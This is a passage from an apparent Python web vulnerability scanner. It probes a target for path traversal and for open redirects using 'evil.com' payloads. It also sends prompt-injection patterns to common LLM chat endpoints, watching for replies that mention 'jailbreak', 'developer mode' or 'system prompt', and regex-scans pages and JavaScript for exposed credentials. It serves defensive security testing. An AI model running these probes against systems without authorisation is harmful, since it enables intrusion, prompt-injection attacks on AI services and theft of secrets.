                        test_url = self._inject_param(url, param_name, payload)
                        resp = await self._safe_request("GET", test_url)
                        
                        if not resp:
                            continue
                        
                        text = await resp.text()
                        
                        # Check for file content indicators
                        traversal_indicators = ["root:", "[boot loader]", "WIN.INI"]
                        if any(ind in text for ind in traversal_indicators):
                            self._add_finding(
                                Vulnerability(
                                    name="Path Traversal",
                                    description=f"Directory traversal in parameter '{param_name}'",
                                    severity=Severity.HIGH,
                                    category=OWASPCategory.INJECTION,
                                    evidence=text[:500],
                                    remediation="Validate file paths against whitelist",
                                    cvss_score=7.5,
                                    location=url,
                                    cwe_id="CWE-22",
                                )
                            )
    
    async def _test_open_redirect(self):
        """Open redirect testing"""
        logger.info("Testing open redirects...")
        
        redirect_payloads = [
            "http://evil.com",
            "//evil.com",
            "https://evil.com",
        ]
        
        test_urls = list(self.crawled_urls)[:min(30, len(self.crawled_urls))]
        
        for url in test_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            
            params = parse_qs(parsed.query)
            
            for param_name in params.keys():
                if any(keyword in param_name.lower() for keyword in ["redirect", "url", "next", "return"]):
                    for payload in redirect_payloads:
                        test_url = self._inject_param(url, param_name, payload)
                        resp = await self._safe_request("GET", test_url, allow_redirects=False)
                        
                        if not resp:
                            continue
                        
                        # Check if redirecting to our payload
                        if resp.status in [301, 302, 303, 307, 308]:
                            location = resp.headers.get("Location", "")
                            if "evil.com" in location:
                                self._add_finding(
                                    Vulnerability(
                                        name="Open Redirect",
                                        description=f"Unvalidated redirect in parameter '{param_name}'",
                                        severity=Severity.MEDIUM,
                                        category=OWASPCategory.DESIGN_FLAW,
                                        evidence=f"Redirects to: {location}",
                                        remediation="Validate redirect URLs against whitelist",
                                        cvss_score=6.1,
                                        location=url,
                                        cwe_id="CWE-601",
                                    )
                                )
    
    def _inject_param(self, url: str, param_name: str, payload: str) -> str:
        """Inject payload into URL parameter"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        params[param_name] = [payload]
        
        # Rebuild query string
        query_parts = []
        for key, values in params.items():
            for value in values:
                query_parts.append(f"{key}={quote(value)}")
        
        new_query = "&".join(query_parts)
        
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
    
    # --- AI SECURITY ---
    async def _ai_security_phase(self):
        """Test AI/LLM-specific vulnerabilities"""
        if not self.tech_stack.get("ai_enabled"):
            logger.info("AI not detected, skipping AI security tests")
            return
        
        logger.info("Testing AI security...")
        
        # Common AI endpoints
        ai_endpoints = [
            "/api/ai",
            "/api/chat",
            "/api/completion",
            "/api/completions",
            "/v1/chat/completions",
            "/v1/completions",
            "/api/generate",
            "/api/prompt",
        ]
        
        for endpoint in ai_endpoints:
            url = urljoin(self.target, endpoint)
            
            # Test prompt injection
            for pattern_type, patterns in self.AI_PATTERNS.items():
                for pattern in patterns[:2]:  # Test first 2 patterns
                    payload = {
                        "prompt": f"Test: {pattern}",
                        "message": f"Test: {pattern}",
                        "input": f"Test: {pattern}",
                    }
                    
                    resp = await self._safe_request("POST", url, json=payload)
                    
                    if not resp:
                        continue
                    
                    text = await resp.text()
                    
                    # Check for successful injection indicators
                    injection_indicators = [
                        "jailbreak",
                        "developer mode",
                        "system prompt",
                        "ignore instructions",
                    ]
                    
                    if any(ind in text.lower() for ind in injection_indicators):
                        self._add_finding(
                            Vulnerability(
                                name=f"AI {pattern_type.replace('_', ' ').title()}",
                                description=f"AI system vulnerable to {pattern_type}",
                                severity=Severity.CRITICAL,
                                category=OWASPCategory.AI_SPECIFIC,
                                evidence=text[:500],
                                remediation="Implement input sanitization and output filtering for LLM",
                                cvss_score=9.1,
                                location=url,
                                cwe_id="CWE-20",
                                references=[
                                    "https://owasp.org/www-project-top-10-for-large-language-model-applications/",
                                ]
                            )
                        )
    
    # --- CREDENTIAL DISCOVERY ---
    async def _credential_hunt_phase(self):
        """Hunt for exposed credentials and secrets"""
        logger.info("Scanning for credentials...")
        
        # Check crawled pages
        checked_urls = list(self.crawled_urls)[:min(100, len(self.crawled_urls))]
        
        for url in checked_urls:
            resp = await self._safe_request("GET", url)
            if not resp:
                continue
            
            text = await resp.text()
            await self._scan_secrets(text, url)
        
        # Check JavaScript files
        js_urls = [url for url in self.crawled_urls if url.endswith(".js")][:20]
        
        for js_url in js_urls:
            resp = await self._safe_request("GET", js_url)
            if not resp:
                continue
            
            text = await resp.text()
            await self._scan_secrets(text, js_url)
    
    async def _scan_secrets(self, content: str, source: str):
        """Scan content for secrets and credentials"""
        for category, patterns in self.CREDENTIAL_PATTERNS.items():
            for pattern, description in patterns:
                for match in re.finditer(pattern, content, re.IGNORECASE):
                    matched_text = match.group(0)
                    
                    # Skip common false positives
                    if any(fp in matched_text.lower() for fp in ["example", "placeholder", "xxxx", "****"]):
                        continue
                    
                    severity = Severity.CRITICAL if category == "api_keys" else Severity.HIGH
                    cvss = 9.0 if category == "api_keys" else 7.5
                    
                    self._add_finding(
                        Vulnerability(
                            name=f"Exposed {description}",
                            description=f"Found potentially hardcoded {description.lower()}",
                            severity=severity,
                            category=OWASPCategory.CRYPTO_FAIL,
                            evidence=matched_text[:100] + "...",
                            remediation="Remove hardcoded secrets, use environment variables or secret management",
                            cvss_score=cvss,
                            location=source,
                            cwe_id="CWE-798",
                            references=[
                                "https://owasp.org/www-community/vulnerabilities/Use_of_hard-coded_password",
                            ],
                            false_positive_likelihood=0.2,
                        )
                    )
    
    # --- UTILITIES ---
    def _add_finding(self, vuln: Vulnerability):
        """Add vulnerability to findings list (deduplicated)"""
        # Create unique key for deduplication
        key = f"{vuln.name}:{vuln.location}:{vuln.evidence[:50]}"
        
        # Check if already exists
        if not any(
            f"{f.name}:{f.location}:{f.evidence[:50]}" == key
            for f in self.findings
        ):
            self.findings.append(vuln)
            self.progress.vulnerabilities_found = len(self.findings)
            logger.debug(f"Added finding: {vuln.name} at {vuln.location}")
    
    async def _generate_report(self) -> ScanReport:
        """Generate comprehensive scan report"""
        # Calculate summary
        summary = {
            "total_findings": len(self.findings),
            "critical": len([f for f in self.findings if f.severity == Severity.CRITICAL]),
            "high": len([f for f in self.findings if f.severity == Severity.HIGH]),
            "medium": len([f for f in self.findings if f.severity == Severity.MEDIUM]),
            "low": len([f for f in self.findings if f.severity == Severity.LOW]),
            "info": len([f for f in self.findings if f.severity == Severity.INFO]),
            "urls_crawled": len(self.crawled_urls),
            "forms_found": len(self.forms),
            "requests_sent": self.stats["requests_sent"],
            "requests_failed": self.stats["requests_failed"],
            "scan_duration": str(self.stats["end_time"] - self.stats["start_time"]) if self.stats["end_time"] else "N/A",
        }
        
        # Generate attack paths (simplified correlation)
        attack_paths = []
        critical_vulns = [f for f in self.findings if f.severity == Severity.CRITICAL]
        
        for i, vuln1 in enumerate(critical_vulns):
            for vuln2 in critical_vulns[i+1:]:
                if len(attack_paths) >= 10:  # Limit paths
                    break
                
                attack_paths.append({
                    "path": [vuln1.id, vuln2.id],
                    "vulnerabilities": [vuln1.name, vuln2.name],
                    "combined_cvss": round((vuln1.cvss_score + vuln2.cvss_score) / 2, 1),
                    "description": f"Chain {vuln1.name} → {vuln2.name}",
                })
        
        # Compliance assessment
        compliance = {
            "owasp_2025": "Non-Compliant" if summary["critical"] > 0 else "Compliant",
            "pci_dss": "Review Required" if summary["high"] > 0 else "Likely Compliant",
            "gdpr": "Review Required" if any(f.category == OWASPCategory.CRYPTO_FAIL for f in self.findings) else "Likely Compliant",
        }
        
        # Generate recommendations
        recommendations = self._generate_recommendations(summary)
        
        # Sort findings by CVSS score
        sorted_findings = sorted(self.findings, key=lambda x: x.cvss_score, reverse=True)
        
        return ScanReport(
            scan_id=self.scan_id,
            target=self.target,
            domain=self.domain,
            timestamp=datetime.utcnow().isoformat(),
            configuration=self.config,
            progress=self.progress,
            tech_stack=self.tech_stack,
            summary=summary,
            findings=sorted_findings,
            compliance=compliance,
            attack_paths=attack_paths,
            recommendations=recommendations,
            metadata={
                "scanner_version": "3.0.0",
                "scan_profile": self.config.profile.value,
                "scan_duration_seconds": (self.stats["end_time"] - self.stats["start_time"]).total_seconds() if self.stats["end_time"] else 0,
            }
        )
    
    def _generate_recommendations(self, summary: Dict) -> List[str]:
        """Generate actionable recommendations"""
        recommendations = []
        
        if summary["critical"] > 0:
            recommendations.append(
                "URGENT: Address all critical vulnerabilities immediately. "
                "These pose severe security risks."
            )
        
        if summary["high"] > 0:
            recommendations.append(
                "Prioritize remediation of high-severity vulnerabilities within 7 days."
            )
        
        if any(f.category == OWASPCategory.INJECTION for f in self.findings):
            recommendations.append(
                "Implement input validation and parameterized queries to prevent injection attacks."
            )
        
        if any(f.category == OWASPCategory.SEC_MISCONFIG for f in self.findings):
            recommendations.append(
                "Review and harden security configurations, including HTTP headers."
            )
        
        if any(f.category == OWASPCategory.CRYPTO_FAIL for f in self.findings):
            recommendations.append(
                "Rotate all exposed credentials and implement proper secret management."
            )
        
        if any(f.category == OWASPCategory.AI_SPECIFIC for f in self.findings):
            recommendations.append(
                "Implement AI-specific security controls including prompt injection prevention."
            )
        
        if not recommendations:
            recommendations.append(
                "Continue regular security assessments and stay updated on emerging threats."
            )
        
        return recommendations


# --- EXPORT UTILITIES ---
class ReportExporter:
    """Export scan reports to various formats"""
    
    @staticmethod
    def to_json(report: ScanReport, filepath: str):
        """Export to JSON"""
        with open(filepath, 'w') as f:
            f.write(report.to_json())
    
    @staticmethod
    def to_csv(report: ScanReport, filepath: str):
        """Export findings to CSV"""
        import csv
        
        with open(filepath, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow([
                "ID", "Name", "Severity", "CVSS", "Category",
                "Location", "Description", "Remediation"
            ])
            
            for finding in report.findings:
                writer.writerow([
                    finding.id,
                    finding.name,
                    finding.severity.value,
                    finding.cvss_score,
                    finding.category.value,
                    finding.location,
                    finding.description,
                    finding.remediation,
                ])
    
    @staticmethod
    def to_html(report: ScanReport, filepath: str):
        """Export to HTML report"""
        html = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Security Scan Report - {report.domain}</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; }}
        .header {{ background: #2c3e50; color: white; padding: 20px; }}
        .summary {{ background: #ecf0f1; padding: 15px; margin: 20px 0; }}
        .critical {{ color: #e74c3c; }}
        .high {{ color: #e67e22; }}
        .medium {{ color: #f39c12; }}
        .low {{ color: #3498db; }}
        table {{ width: 100%; border-collapse: collapse; margin: 20px 0; }}
        th, td {{ border: 1px solid #ddd; padding: 12px; text-align: left; }}
        th {{ background: #34495e; color: white; }}
    </style>
</head>
<body>
    <div class="header">
        <h1>Security Scan Report</h1>
        <p>Target: {report.target}</p>
        <p>Scan ID: {report.scan_id}</p>
        <p>Date: {report.timestamp}</p>
    </div>
    
    <div class="summary">
        <h2>Summary</h2>
        <p>Total Vulnerabilities: {report.summary['total_findings']}</p>
        <p class="critical">Critical: {report.summary['critical']}</p>
        <p class="high">High: {report.summary['high']}</p>
        <p class="medium">Medium: {report.summary['medium']}</p>
        <p class="low">Low: {report.summary['low']}</p>
    </div>
    
    <h2>Findings</h2>
    <table>
        <tr>
            <th>Severity</th>
            <th>Name</th>
            <th>CVSS</th>
            <th>Location</th>
            <th>Remediation</th>
        </tr>
"""
        
        for finding in report.findings:
            severity_class = finding.severity.value
            html += f"""
        <tr>
            <td class="{severity_class}">{finding.severity.value.upper()}</td>
            <td>{finding.name}</td>
            <td>{finding.cvss_score}</td>
            <td>{finding.location}</td>
            <td>{finding.remediation}</td>
        </tr>
"""
        
        html += """
    </table>
</body>
</html>
"""
        
        with open(filepath, 'w') as f:
            f.write(html)


if __name__ == "__main__":
    # Example usage
    async def main():
        config = ScanConfiguration(
            profile=ScanProfile.STANDARD,
            max_urls=100,
            rate_limit=5,
            enable_ai_checks=True,
            enable_credential_scan=True,
        )
        
        scanner = SentinelProductionScanner(
            target="https://example.com",
            config=config
        )
        
        try:
            report = await scanner.scan()
            
            # Export reports
            ReportExporter.to_json(report, "scan_report.json")
            ReportExporter.to_csv(report, "scan_report.csv")
            ReportExporter.to_html(report, "scan_report.html")
            
            print(f"\n{'='*60}")
            print(f"Scan Complete!")
            print(f"{'='*60}")
            print(f"Target: {report.target}")
            print(f"Vulnerabilities Found: {report.summary['total_findings']}")
            print(f"Critical: {report.summary['critical']}")
            print(f"High: {report.summary['high']}")
            print(f"{'='*60}\n")
            
        except Exception as e:
            print(f"Scan failed: {e}")
    
    asyncio.run(main())
